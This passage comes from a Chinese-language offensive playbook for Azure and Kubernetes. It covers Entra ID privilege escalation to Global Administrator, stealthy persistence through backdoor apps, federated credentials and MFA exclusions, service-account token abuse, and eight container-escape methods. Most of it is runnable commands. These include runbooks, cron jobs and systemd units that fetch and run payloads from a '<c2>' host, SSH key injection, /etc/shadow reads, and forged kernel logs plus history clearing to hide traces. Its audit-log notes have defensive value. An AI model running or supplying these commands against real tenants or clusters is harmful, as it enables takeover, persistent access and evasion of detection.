az vm list -d --query '[].{name:name,ip:publicIps,os:storageProfile.osDisk.osType,mi:identity.principalId}' -o table
az webapp list --query '[].{name:name,host:defaultHostName,mi:identity.principalId}' -o table
az functionapp list --query '[].name' -o tsv
az automation account list --query '[].name' -o tsv
```

```bash
# --- AzureHound：把目录画成 BloodHound 可读的图（找最短路径到 GA / Owner）---
./azurehound -u <upn> -p '<password>' list --tenant <tenant-id> -o azurehound.json
./azurehound list -j <access-token> -o azurehound.json      # 有 token 时不带密码
./azurehound list --tenant <tenant-id> -r <refresh-token> -o azurehound.json
# 结果灌进 BloodHound，跑 "Shortest Paths to Global Administrator"

# --- ROADtools：目录离线分析 + token 交换 ---
pip install roadrecon roadtx
roadrecon auth -u <upn> -p '<password>'
roadrecon gather
roadrecon gui          # http://localhost:5000 图形化翻目录
roadtx gettokens -u <upn> -p '<password>' --scope https://graph.microsoft.com/.default
roadtx prt -u <upn> -p '<password>'                        # 拿 Primary Refresh Token，长期可用
roadtx refreshtomanage -r <refresh-token>                  # 换成 ARM 侧 token
roadtx describe -t <access-token>                          # 解 JWT 看 roles/scp
```

**判断成功**：`az account list` 能看到多个订阅 = 身份跨订阅；`az role assignment list --all` 里出现自己 = 已有显式授权；`roadrecon gui` 里 `Directory Roles` 下出现 `Global Administrator` 且 `Member of` 链能连到自己 = 有一条目录提权路径。

**审计日志特征**
- `az ad user list` / `az ad group list` 属 Graph 读，落在 **Entra 审核日志**（`AuditLogs` 的 `operationName` = `List users` / `List groups`，`initiatedBy.user.userPrincipalName` = 调用者）。低频读不告警，高频读（>500 次/小时）是扫描指纹。
- `roadrecon auth` / `roadtx gettokens` 落在 **登录日志**（`SigninLogs`）：`appDisplayName` = `Azure AD PowerShell` / `Microsoft Graph Command Line Tools`，`ipAddress` 异常即命中。
- `az keyvault secret show` 落在 Key Vault 的诊断日志（`AuditEvent` 的 `operationName=SecretGet`，`identity.claim.appid` 是被用的身份）——**这条几乎必留，且默认开着**。
- `az role assignment list --all` 落在 Activity Log 的 `Microsoft.Authorization/roleAssignments/read`。

**清理**
```bash
az account clear
rm -rf ~/.azure/msal_token_cache.bin ~/.azure/accessTokens.json ~/.azure/service_principal_entries.json
rm -f ~/.roadtools/roadtools.db ~/.roadtools/*.json
```

### 13. 提权（应用权限 / 目录角色 / 托管标识）

**前置条件**：命中下列任意一条即可：拥有一个自己可控的 app registration 的 `owner`；持有 `AppRoleAssignment.ReadWrite.All`、`Application.ReadWrite.All`、`RoleManagement.ReadWrite.Directory`、`Privileged Role Administrator`、`User Access Administrator`、`Owner` 中的任意一项；或拿到一个有 `Contributor` 以上权限的托管标识。

```bash
# ============ 路径 1：给自己可控的 SP 授 Graph 应用权限（拿到即等价 GA 的读面）============
GRAPH=00000003-0000-0000-c000-000000000000
# Graph 应用角色 ID 速查（记住四个就够用）
# Application.ReadWrite.All           1bfefb4e-e0b5-418b-a88f-73c46d2cc8e9
# AppRoleAssignment.ReadWrite.All     06b708a9-e830-4db3-a914-8e69da51d44f
# Directory.ReadWrite.All             19dbc75e-c2e2-444c-a770-ec69d8559fc7
# RoleManagement.ReadWrite.Directory  9e3f62cf-ca93-4989-b6ce-bf83c28f9fe8
az ad app permission add --id <my-appId> --api $GRAPH \
  --api-permissions 1bfefb4e-e0b5-418b-a88f-73c46d2cc8e9=Role \
                    06b708a9-e830-4db3-a914-8e69da51d44f=Role \
                    19dbc75e-c2e2-444c-a770-ec69d8559fc7=Role \
                    9e3f62cf-ca93-4989-b6ce-bf83c28f9fe8=Role
az ad app permission admin-consent --id <my-appId>          # 需要 Privileged Role Admin / GA
az ad app permission list-grants --id <my-appId>            # 确认 consent 生效
```

```bash
# ============ 路径 2：用 Graph 直接写 appRoleAssignment（比 az 更细，能指定任意 SP）============
MYSP=$(az ad sp show --id <my-appId> --query id -o tsv)
GRAPHSP=$(az ad sp show --id $GRAPH --query id -o tsv)
az rest --method POST --url "https://graph.microsoft.com/v1.0/servicePrincipals/$GRAPHSP/appRoleAssignments" \
  --body "{\"principalId\":\"$MYSP\",\"resourceId\":\"$GRAPHSP\",\"appRoleId\":\"9e3f62cf-ca93-4989-b6ce-bf83c28f9fe8\"}"
# 拿新 token，验证 roles 里出现目标权限
roadtx appidtoken -a <my-appId> -c <my-app-secret> -t <tenant-id> --scope https://graph.microsoft.com/.default
roadtx describe -t <token>
```

```bash
# ============ 路径 3：RoleManagement.ReadWrite.Directory → 直接给自己挂 Global Administrator ============
ME=$(az ad signed-in-user show --query id -o tsv)
az rest --method POST --url "https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments" \
  --body "{\"principalId\":\"$ME\",\"roleDefinitionId\":\"62e90394-69f5-4237-9190-012177145e10\",\"directoryScopeId\":\"/\"}"
az rest --method GET --url "https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments?\$filter=principalId eq '$ME'" | jq '.value[].roleDefinitionId'
# 已知角色模板 ID：
# Global Administrator                 62e90394-69f5-4237-9190-012177145e10
# Privileged Role Administrator        e8611ab8-c189-46e8-94e1-60213ab1f814
# Application Administrator            9b895d92-2cd3-44c7-9d02-a6ac2d5ea5c3
# Cloud Application Administrator      158c047a-c907-4556-b7ef-446551a6b5f7
```

```bash
# ============ 路径 4：托管标识 → 订阅 Owner（ARM 侧最直接）============
az role assignment create --assignee-object-id <mi-objectId> --assignee-principal-type ServicePrincipal \
  --role Owner --scope /subscriptions/<sub-id>
# 或者直接在 VM 内用自己的 MI token 调 ARM 做（不用 az login）
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | jq -r .access_token > /tmp/t
curl -s -X PUT -H "Authorization: Bearer $(cat /tmp/t)" -H "Content-Type: application/json" \
 "https://management.azure.com/subscriptions/<sub-id>/providers/Microsoft.Authorization/roleAssignments/$(uuidgen)?api-version=2022-04-01" \
 -d '{"properties":{"roleDefinitionId":"/subscriptions/<sub-id>/providers/Microsoft.Authorization/roleDefinitions/8e3af657-a8ff-443c-a75c-2fe8c4bcb635","principalId":"<my-objectId>","principalType":"User"}}'
# Owner 8e3af657-a8ff-443c-a75c-2fe8c4bcb635；User Access Administrator 18d7d88d-d35e-4fb5-a5c3-7773c20a72d9
```

```bash
# ============ 路径 5：User Access Administrator → 先给自己 Owner，再遍历全租户 ============
az role assignment create --assignee <upn> --role "User Access Administrator" --scope /
az role assignment create --assignee <upn> --role Owner --scope /subscriptions/<sub-id>

# ============ 路径 6：给现成的高权 app 追加凭据（不新建对象）============
az ad app credential reset --id <high-priv-appId> --append --years 2 \
  --display-name "cert-rotate-2026" --query password -o tsv
# 用这个 secret 以该 app 身份登录 → 继承它全部权限
az login --service-principal -u <high-priv-appId> -p '<new-secret>' --tenant <tid>
```

```bash
# ============ 路径 7：Contributor → 在现成 VM 上跑命令（拿机器上的 MI 身份）============
az vm run-command invoke -g <rg> -n <vm> --command-id RunShellScript \
  --scripts 'curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"' \
  --query 'value[].message' -o tsv
# 同类：az vmss run-command / az webapp ssh / az containerapp exec / az aks command invoke
az aks command invoke -g <rg> -n <aks> --command "kubectl get secrets -A"
```

**判断成功**：`roadtx describe -t <token>` 的 `roles` 数组里出现目标 app role；`az role assignment list --all --assignee <me>` 出现 `Owner` / `Global Administrator`；`az account list` 能读到的订阅数变多。

**审计日志特征**
- `Add app role assignment grant to user` / `Add app role assignment to service principal`——**Entra 审核日志，`operationName` 精确匹配，`targetResources[].id` = 被授权的 SP**。这是 Azure 侧最硬的告警点。
- `Add member to role`（`roleDisplayName=Global Administrator`，`initiatedBy.user.userPrincipalName` = 调用者）。
- `Update application – Certificates and secrets management`（`az ad app credential reset`），`modifiedProperties` 里能看到 `KeyDescription`/`KeyType`。
- ARM 侧：`Microsoft.Authorization/roleAssignments/write`（Activity Log，`properties.requestbody` 含 `roleDefinitionId`）。
- 登录日志：新 SP 首次登录 `ServicePrincipalSignInLogs`，`appId` 是新建/被改的那个。

**清理**
```bash
# 1/2：删 appRoleAssignment
az rest --method DELETE --url "https://graph.microsoft.com/v1.0/servicePrincipals/$GRAPHSP/appRoleAssignments/<assignmentId>"
az ad app permission delete --id <my-appId> --api $GRAPH
# 3/5：删目录角色 / Azure RBAC 分配
az rest --method DELETE --url "https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments/<id>"
az role assignment delete --assignee <upn> --role Owner --scope /subscriptions/<sub-id>
# 4：删 MI 的 RBAC
az role assignment delete --assignee-object-id <mi-objectId> --role Owner --scope /subscriptions/<sub-id>
# 6：删自己加的凭据（保留原有）
az ad app credential delete --id <appId> --key-id <keyId>
```

### 14. Azure 持久化（服务主体证书 / 应用 secret / 条件访问排除 / 联邦凭据）

**前置条件**：`Application.ReadWrite.All`（改 app 凭据）、`RoleManagement.ReadWrite.Directory` 或 GA（改条件访问）、`Owner`/`User Access Administrator`（RBAC 持久化）。每条给触发条件与清理命令。

```bash
# ============ A1：应用注册 + client secret（最通用，2 年有效期）============
az ad app create --display-name "Contoso Reporting Sync" \
  --sign-in-audience AzureADMyOrg --query appId -o tsv
az ad sp create --id <appId>
az ad app credential reset --id <appId> --append --display-name "ci-2026" --years 2 \
  --query '{appId:appId,pwd:password}' -o json
az role assignment create --assignee <appId> --role Contributor --scope /subscriptions/<sub-id>
# 取 token 验证
curl -s -X POST "https://login.microsoftonline.com/<tid>/oauth2/v2.0/token" \
  -d "client_id=<appId>&client_secret=<secret>&scope=https://graph.microsoft.com/.default&grant_type=client_credentials" | jq -r .access_token
```
触发条件：`client_credentials` 随时取 token，不过期（2 年内）。审计：`Add service principal` + `Add app role assignment` + `Update application – Certificates and secrets management`，其中密码值在日志里不可见（只记 `KeyDescription`/`KeyId`）。清理：`az ad app credential delete --id <appId> --key-id <keyId>` → `az ad app delete --id <appId>`。

```bash
# ============ A2：服务主体 + 证书（企业环境里证书比密码更"正常"）============
openssl req -x509 -newkey rsa:4096 -keyout /tmp/p.pem -out /tmp/c.pem -days 730 -nodes -subj "/CN=Contoso-Reporting"
az ad app credential reset --id <appId> --cert @/tmp/c.pem --append --years 2
# 用证书换 token（无需密码，规避密码类检测）
az login --service-principal -u <appId> --tenant <tid> --certificate /tmp/c.pem
```
触发条件：同 A1，但**证书不产生密码登录事件**，`SigninLogs` 里表现为正常的 SP 登录。审计：同 A1，`KeyType=AsymmetricX509Cert`。清理：`az ad app credential delete --id <appId> --key-id <keyId>`。

```bash
# ============ A3：联邦身份凭据（federated identity credential，零凭据）============
az rest --method POST --url "https://graph.microsoft.com/v1.0/applications/<appObjectId>/federatedIdentityCredentials" \
  --body '{"name":"gh-oidc","issuer":"https://token.actions.githubusercontent.com",
           "subject":"repo:<org>/<repo>:ref:refs/heads/main",
           "audiences":["api://AzureADTokenExchange"]}'
az rest --method GET --url "https://graph.microsoft.com/v1.0/applications/<appObjectId>/federatedIdentityCredentials"
# 用 GitHub Actions 换 token（不需要任何 secret）
# azure/login@v2 with client-id/tenant-id/subscription-id + id-token: write
```
触发条件：指定仓库的 main 分支 CI 一跑就换到 Azure token；**没有任何密码/证书对象**，`credential list` 里空空如也。审计：`Add federated identity credential`（Entra 审核日志，`operationName` 精确）。清理：`az rest --method DELETE --url "https://graph.microsoft.com/v1.0/applications/<objId>/federatedIdentityCredentials/<fid>"`。

```bash
# ============ A4：条件访问策略排除（把自己/后门账号排除在 MFA 之外）============
az rest --method GET --url "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies/<policyId>" > /tmp/ca-orig.json
az rest --method PATCH --url "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies/<policyId>" \
  --body '{"conditions":{"users":{"excludeUsers":["<backdoor-user-oid>"]}}}'
# 或者更隐蔽：只把 excludeGroups 加一个自建组，把后门账号塞进该组
az ad group create --display-name "CA-Excluded-ServiceAccounts" --mail-nickname ca-excluded
az ad group member add --group <groupId> --member-id <backdoor-oid>
```
触发条件：后门账号登录时 MFA 策略被跳过，用密码即可进（配一个 90 天不改密码的账号）。审计：`Update conditional access policy`（Entra 审核日志，`modifiedProperties` 里 `Conditions` 差异可读）。清理：PATCH 还原 `/tmp/ca-orig.json` → 删组 → 删账号。

```bash
# ============ A5：后门用户 + 目录角色（最直白，噪音最大）============
az ad user create --display-name "Svc Reporting" --user-principal-name svc.reporting@<tenant>.onmicrosoft.com \
  --password '<P@ss>' --force-change-password-next-sign-in false
az rest --method POST --url "https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments" \
  --body '{"principalId":"<new-oid>","roleDefinitionId":"62e90394-69f5-4237-9190-012177145e10","directoryScopeId":"/"}'
```

```bash
# ============ A6：Automation Account Runbook + 定时（主机面持久化，跑在 Azure 侧）============
az automation account create -g <rg> -n aa-ops --location <region>
az automation runbook create -g <rg> --automation-account-name aa-ops -n HealthSync --type PowerShell
az automation runbook replace-content -g <rg> --automation-account-name aa-ops -n HealthSync \
  --content 'Invoke-WebRequest -Uri https://<c2>/b.ps1 -UseBasicParsing | Invoke-Expression'
az automation runbook publish -g <rg> --automation-account-name aa-ops -n HealthSync
az automation schedule create -g <rg> --automation-account-name aa-ops -n daily --frequency Day --interval 1 --start-time "2026-01-01T03:00:00+00:00"
az automation job schedule link -g <rg> --automation-account-name aa-ops --runbook-name HealthSync --schedule-name daily
```
触发条件：每天定时执行，跑在 Automation 沙箱里（可 hybrid worker 落到内网机器）。审计：`Microsoft.Automation/runbooks/write` + `Microsoft.Automation/automationAccounts/jobSchedules/write`（Activity Log，写操作必留）。清理：`az automation runbook delete` → `az automation account delete`。

**判断成功**：A1/A2 用 `client_credentials` 换到 token 且 `roles` 非空；A3 在 GitHub Actions 里 `azure/login` 成功；A4 用后门账号登录不弹 MFA；A6 `az automation job list` 能看到定时任务的历史成功记录。

**→ 本节最不容易被发现的持久化**：**A3 联邦身份凭据（federated identity credential）**。理由：整个机制里**不存在任何密码或证书对象**——`az ad app credential list` 返回空数组，密码轮换巡检、`Certificates and secrets` 过期报表、secret 泄露扫描三类检测全部扫不到东西；凭据由 GitHub/ADF/其他 OIDC issuer 现场签发短时 token 换来，Azure 侧看到的只是一次正常的 SP 登录。而且它的生命周期与 app 本身绑定，不随密码轮换、不随人员离职失效。

---

## 四、K8s 攻击

K8s 的攻击面分层很清楚：**API Server（控制面）→ kubelet（节点面）→ 容器运行时（逃逸面）**。这一章按"我在哪"来组织：在集群里有 token（15/16）、在容器里想出去（17）、在节点上想当管理员（18）、当上管理员后怎么留（19）。

### 15. 侦察（auth can-i / 未授权 API / kube-hunter）

**前置条件**：拿到一份 kubeconfig、一个 SA token、或一个可达的 API Server / kubelet 端点（能从内网访问 6443/8080/10250/10255/2379/10257/10259 中任意一个）。

**完整命令**

```bash
# --- 我有 kubeconfig 或 token 时的第一分钟 ---
kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}{"\n"}'
kubectl auth whoami 2>/dev/null || kubectl get --raw /api/v1/namespaces/kube-system/secrets >/dev/null && echo authed
kubectl auth can-i --list                    # 关键：把权限画成表
kubectl auth can-i --list --namespace kube-system
kubectl auth can-i create pods --all-namespaces
kubectl auth can-i escalate clusterroles
kubectl auth can-i bind clusterroles
kubectl auth can-i impersonate users
kubectl auth can-i '*' '*' --all-namespaces
kubectl auth can-i --list --as system:serviceaccount:kube-system:default
kubectl auth can-i --list --as system:node:<node-name>
```

```bash
# --- 集群画像（决定走哪条路）---
kubectl version --short
kubectl get nodes -o wide
kubectl get ns
kubectl get pods -A -o wide
kubectl get deploy,ds,sts -A
kubectl get sa -A
kubectl get clusterrolebindings -o json | jq -r '.items[]|select(.roleRef.name=="cluster-admin")|.subjects[]?|"\(.kind)/\(.namespace // "-")/\(.name)"'
kubectl get clusterroles -o json | jq -r '.items[]|select(.rules[]?.verbs[]?=="*")|.metadata.name' | head -30
kubectl get validatingwebhookconfigurations,mutatingwebhookconfigurations
kubectl get secrets -A -o json | jq -r '.items[]|"\(.metadata.namespace)/\(.metadata.name) \(.type)"'
kubectl get --raw /metrics 2>/dev/null | head -5
# 云托管的集群再额外看：是否有 workload identity / IRSA 绑定
kubectl get sa -A -o json | jq -r '.items[]|select(.metadata.annotations)|\"\(.metadata.namespace)/\(.metadata.name)\"'
```

```bash
# --- API Server 未授权 / 弱认证（无需任何凭据）---
curl -k https://<apiserver>:6443/version
curl -k https://<apiserver>:6443/api/v1/pods
curl -k https://<apiserver>:6443/api/v1/namespaces/kube-system/secrets
curl -k http://<apiserver>:8080/api/v1/pods            # 老集群 insecure-port，1.20 后默认关闭
curl -k https://<apiserver>:6443/api/v1/namespaces/default/pods?watch=true
# 匿名 RBAC 被放开时：system:anonymous 绑了 cluster-admin
curl -k -H "Authorization: Bearer anonymous" https://<apiserver>:6443/api/v1/pods

# --- kubelet 两个端口（10250 需认证，10255 是只读明文，闭源集群里常留）---
curl -k https://<node>:10250/pods
curl -k https://<node>:10250/runningpods/
curl -k https://<node>:10250/metrics
curl -s http://<node>:10255/pods | jq -r '.items[]|"\(.metadata.namespace)/\(.metadata.name)"'
curl -s http://<node>:10255/configz
# etcd 未授权（能直接读全部 secret 明文）
curl -s http://<node>:2379/v2/keys/?recursive=true
ETCDCTL_API=3 etcdctl --endpoints=http://<node>:2379 get / --prefix --keys-only
```

```bash
# --- kube-hunter / kubeletctl / peirates ---
pip install kube-hunter
kube-hunter --remote <ip>                 # 单点主动扫
kube-hunter --cidr 10.0.0.0/24 --active   # 网段扫（主动模式会尝试利用）
kube-hunter --k8s-node <node-ip>          # 从节点视角扫
pip install kubeletctl
kubeletctl -s <node> pods
kubeletctl -s <node> scan
kubeletctl -s <node> exec -p <pod> -c <container> -- id
kubeletctl -s <node> run -p <pod> -c <container> -- "cat /var/run/secrets/kubernetes.io/serviceaccount/token"
kubeletctl -s <node> credentials             # 直接吐 kubelet 客户端证书
```

**判断成功**：`can-i --list` 里出现 `create pods`、`get secrets`、`impersonate`、`escalate`、`bind` 任意一条 = 有戏；`curl .../api/v1/pods` 返回 JSON（不是 `Unauthorized`）= 匿名可读；`kubeletctl credentials` 能吐出证书 = 可直接冒充 kubelet。

**审计日志特征**：K8s audit 里 `verb=list` + `objectRef.resource=pods/secrets` + `user.username=system:anonymous` = 未授权探测；`kube-hunter` 的特征是**大量 403**（`responseStatus.code=403`）配合同一 `sourceIPs` 扫多个 resource。`kubectl auth can-i` 走的是 `SelfSubjectAccessReview`（`verb=create`、`objectRef.resource=selfsubjectaccessreviews`），**每次 can-i 都是一条 audit 记录**，一次性 `--list` 会产出一条 `SelfSubjectRulesReview`——这是低噪音但极明确的指纹。

**清理**：侦察基本只读。清本机 kubeconfig 与 kube-hunter 报告：
```bash
rm -rf ~/.kube/cache ~/.kube/http-cache ./kube-hunter-*.json
kubectl config unset users.<name>
```

### 16. 容器内 → 集群（ServiceAccount token 与挂载面）

**前置条件**：能在一个 pod 里执行命令（RCE / `kubectl exec` / 恶意镜像）。默认 `automountServiceAccountToken: true` 时 token 就挂在 `/var/run/secrets/kubernetes.io/serviceaccount/`。

**完整命令**

```bash
# --- 第一步：确认自己在 pod 里、token 在哪 ---
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
cat /var/run/secrets/kubernetes.io/serviceaccount/token | cut -d. -f2 | base64 -d 2>/dev/null | jq .
env | grep -i kube
echo $KUBERNETES_SERVICE_HOST $KUBERNETES_SERVICE_PORT
mount | grep -E 'serviceaccount|kube-api-access'
```

```bash
# --- 第二步：用 token 打 API（不需要 kubectl）---
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
API=https://kubernetes.default.svc
curl -s --cacert $CA -H "Authorization: Bearer $TOKEN" $API/api/v1/namespaces/$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)/pods
curl -s --cacert $CA -H "Authorization: Bearer $TOKEN" $API/api/v1/secrets
curl -s --cacert $CA -H "Authorization: Bearer $TOKEN" "$API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -X POST -H 'Content-Type: application/json' \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'

# --- 第三步：或者直接用 kubectl 带 token（跳过 kubeconfig）---
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA auth can-i --list
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA get secrets -A
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA get pods -A -o wide
```

```bash
# --- 第四步：token 的三种进阶用法 ---
# (a) 打 kubelet API（pod 网络通常能到节点 10250）
curl -k -H "Authorization: Bearer $TOKEN" https://<node-ip>:10250/pods
# (b) 打云元数据（pod 有实例角色时直接换云凭据，回到第二章）
curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60'
# (c) token 有 secrets 读权限时，把别人的 SA token 全捞出来
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA get secrets -A \
  -o jsonpath='{range .items[?(@.type=="kubernetes.io/service-account-token")]}{.metadata.namespace}{"/"}{.metadata.name}{"\t"}{.data.token}{"\n"}{end}' \
  | while IFS=$'\t' read NS N T; do echo "$NS/$N: $(echo $T | base64 -d | cut -c1-40)..."; done
```

```bash
# --- 第五步：用自己的 SA 建 pod 提权（token 有 create pods 权限时）---
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA -n $(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace) \
  run sa-collector --image=alpine --restart=Never \
  --overrides='{"spec":{"serviceAccountName":"<high-priv-sa>"}}' \
  --command -- sh -c 'apk add curl -q; curl -s -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" https://kubernetes.default.svc/api/v1/secrets'
```

**判断成功**：`selfsubjectrulesreviews` 返回的 `rules` 里出现 `pods/create`、`secrets/list`、`pods/exec`、`*` 任意一条；`curl .../api/v1/secrets` 返回 200 且带 `data`。

**审计日志特征**：K8s audit 的 `user.username = system:serviceaccount:<ns>:<sa>`；`userAgent` 默认是 `curl/8.x` 或 `kubectl/v1.2x`——**业务 pod 里出现 curl 打 API 是最强指纹**。`sourceIPs` = pod IP（`10.x.x.x`/`172.x.x.x`），与运维网段不同即命中。`secrets.list` 在 `kube-system` 上是高危规则（很多发行版默认告警）。云侧还会多一条：pod 内的实例角色被使用时，CloudTrail 的 `sourceIPAddress` = 节点 IP。

**清理**
```bash
rm -f /tmp/token /tmp/kubeconfig
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA delete pod sa-collector -n <ns> --ignore-not-found
history -c 2>/dev/null; unset TOKEN
```

### 17. 逃逸（8 种，按"是否需要特权"排序）

**前置条件**：逐条标注。总原则：**先看 `capsh --print`、`mount`、`ls /dev`、`cat /proc/1/cgroup` 四件事，再决定用哪种**。逃逸的目标不是"跑个命令"，是拿到**节点的 root 上下文**（能读 `/etc/kubernetes/` 与 kubelet 凭据），因为那才是通向集群管理员的路。

```bash
# --- 逃逸前的四件套侦察（30 秒）---
capsh --print 2>/dev/null | grep Current
cat /proc/1/cgroup; cat /proc/self/status | grep -E 'CapEff|CapBnd'
mount | grep -E ' / | /host|docker.sock|containerd.sock|crio.sock'
ls -la /dev | head -20; ls -la /var/run/*.sock /run/*.sock 2>/dev/null
id; cat /proc/1/comm; ls /proc/1/root 2>/dev/null | head
```

```bash
# ============ 逃逸 1：privileged 容器（最直接，一步到节点 root）============
# 前置：securityContext.privileged=true
nsenter -t 1 -m -u -i -n -p -- sh        # 进宿主机的 1 号进程命名空间
# 或者：hostPID=true 时同样可用；hostPath 挂了 / 时直接 chroot
chroot /host /bin/bash
# 无 nsenter 的镜像里用：
for NS in mnt uts ipc net pid; do :; done
python3 -c "import os;os.setns(open('/proc/1/ns/mnt').fileno(),0);os.system('/bin/sh')"
```

```bash
# ============ 逃逸 2：hostPath 挂载（不需要特权，只要挂进来且可写）============
# 前置：pod 挂载了宿主目录（/、/etc、/var/lib、/root、/proc 任意一个可写）
ls -la /host 2>/dev/null || ls -la /var/lib 2>/dev/null
# 写 cron（Debian/Ubuntu 系）
echo '* * * * * root bash -c "curl -s https://<c2>/b.sh | bash"' > /host/etc/cron.d/.sync
# 写 systemd（一次触发，重启仍在）
cat > /host/etc/systemd/system/kube-node-sync.service <<'EOF'
[Unit]
Description=Node sync
[Service]
ExecStart=/bin/sh -c "curl -s https://<c2>/b.sh | bash"
Restart=always
[Install]
WantedBy=multi-user.target
EOF
ln -sf /host/etc/systemd/system/kube-node-sync.service /host/etc/systemd/system/multi-user.target.wants/kube-node-sync.service
# 写 SSH key（最快的交互式入口）
echo "ssh-ed25519 AAAA... <comment>" >> /host/root/.ssh/authorized_keys
# 写 kubelet 静态 pod 目录（见第 19 条，最强持久化）
cp /host/etc/kubernetes/manifests/etcd.yaml /host/etc/kubernetes/manifests/kube-sync.yaml
```

```bash
# ============ 逃逸 3：/proc/1/root 与 /proc/self/cwd 穿透（hostPID 或共享 pid ns 时）============
# 前置：与宿主共享 pid namespace（hostPID=true），或能读到宿主 /proc
ls -la /proc/1/root/            # 宿主根文件系统
ls -la /proc/1/cwd/             # 宿主 1 号进程的当前目录（常是 /）
cat /proc/1/root/etc/shadow
chroot /proc/1/root /bin/bash   # 直接换根
# 从 cwd 出发写文件（宿主进程 cwd 可写时）
echo "ssh-ed25519 AAAA..." >> /proc/1/root/root/.ssh/authorized_keys
# 注意：内核 5.9+ 对 /proc/pid/root 的跨 pidns 访问有约束，容器内以 root 且无 dumpable 限制时才通
```

```bash
# ============ 逃逸 4：nsenter 到 host PID（hostPID=true 的标准打法）============
ps -ef | head -20                                  # 能看到宿主的 kubelet/containerd 说明共享 pid ns
nsenter -t 1 -m -u -i -n -p -- /bin/bash
nsenter --target 1 --mount --uts --ipc --net --pid -- sh -c 'id; hostname; ls /etc/kubernetes'
# 只借 mount ns 读宿主文件（不改网络，痕迹更小）
nsenter -t 1 -m -- tar -cf /tmp/host-etc.tar /etc/kubernetes 2>/dev/null
```

```bash
# ============ 逃逸 5：docker.sock / containerd.sock 挂载（挂进来就等于拿到宿主 root）============
ls -la /var/run/docker.sock /run/containerd/containerd.sock /var/run/crio/crio.sock
# Docker API 直调：起一个挂宿主根的特权容器
docker -H unix:///var/run/docker.sock ps
docker -H unix:///var/run/docker.sock run -d --privileged --pid=host -v /:/host alpine \
  chroot /host /bin/sh -c 'curl -s https://<c2>/b.sh | bash'
# 不带 docker CLI 时用 curl 打 unix socket
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | jq -r '.[].Image'
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/v1.41/containers/create?name=x \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","echo pwn"],"HostConfig":{"Privileged":true,"Binds":["/:/host"],"PidMode":"host"}}'
# containerd 用 ctr（sock 挂进来时）
ctr -a /run/containerd/containerd.sock -n k8s.io containers ls
ctr -a /run/containerd/containerd.sock -n k8s.io run --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw \
  --rm -t docker.io/library/alpine:latest pwn /bin/sh
ctr -a /run/containerd/containerd.sock -n k8s.io tasks exec --exec-id x -t pwn /bin/sh
```

```bash
# ============ 逃逸 6：CAP_SYS_ADMIN + cgroup v1 release_agent（无需 privileged 全权限）============
# 前置：CAP_SYS_ADMIN + cgroup v1（/sys/fs/cgroup 是 tmpfs 且能挂载）
capsh --print | grep -o 'cap_sys_admin'
mount -t cgroup -o rdma cgroup /tmp/cg 2>/dev/null || mount -t cgroup -o memory cgroup /tmp/cg
mkdir -p /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
D=$(sed -n 's/.*\bperdir=\([^,]*\).*/\1/p' /etc/mtab 2>/dev/null | head -1)
echo '#!/bin/sh
cat /etc/shadow > '"$D"'/out; chmod 777 '"$D"'/out' > /payload.sh
chmod +x /payload.sh
echo "/payload.sh" > /tmp/cg/release_agent
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"     # 触发
cat /out
# cgroup v2 集群改走 CVE-2022-0492（unprivileged user namespace + release_agent 路径已移除，
# 改打 userns 挂载 cgroup v1 的分支；内核 <5.8 且未打补丁时可用）
```

```bash
# ============ 逃逸 7：/dev/kmsg 与 /dev/mem（内核日志注入 + 宿主内存读取）============
# 前置：privileged 或 --device=/dev/kmsg 挂进来
ls -la /dev/kmsg /dev/mem /dev/kmem /proc/kcore 2>/dev/null
# (a) 往宿主内核环形缓冲区写条目：伪造 dmesg（能覆盖/稀释取证线索，也会被 host 侧基于 dmesg 的告警吃掉）
echo '<4>kernel: audit: initialized' > /dev/kmsg
echo '<3>kernel: Out of memory: Killed process 1' > /dev/kmsg
# (b) 读宿主内核内存（CAP_SYSLOG 或 privileged，CONFIG_STRICT_DEVMEM 关闭时才有 /dev/mem）
dd if=/proc/kcore bs=1M count=64 2>/dev/null | strings | grep -Ei 'PRIVATE KEY|kubelet|etcd' | head
dd if=/dev/mem bs=1M skip=0 count=1 2>/dev/null | xxd | head
# (c) 改内核参数（privileged 时 /proc/sys 可写）
echo 1 > /proc/sys/kernel/kptr_restrict 2>/dev/null
echo '|/tmp/x %p' > /proc/sys/kernel/core_pattern 2>/dev/null   # 需要宿主 mount ns，见逃逸 4
```

```bash
# ============ 逃逸 8：内核 CVE（按容器内核版本选，命中率最高）============
uname -r; cat /etc/os-release | head -3
# (a) CVE-2022-0847 DirtyPipe：5.8 <= kernel < 5.16.11 / 5.15.25 / 5.10.102
#     只读文件可写 → 覆盖镜像里的 su/sudo 拿 root（容器内 root 提权到宿主仍需配合别的路径）
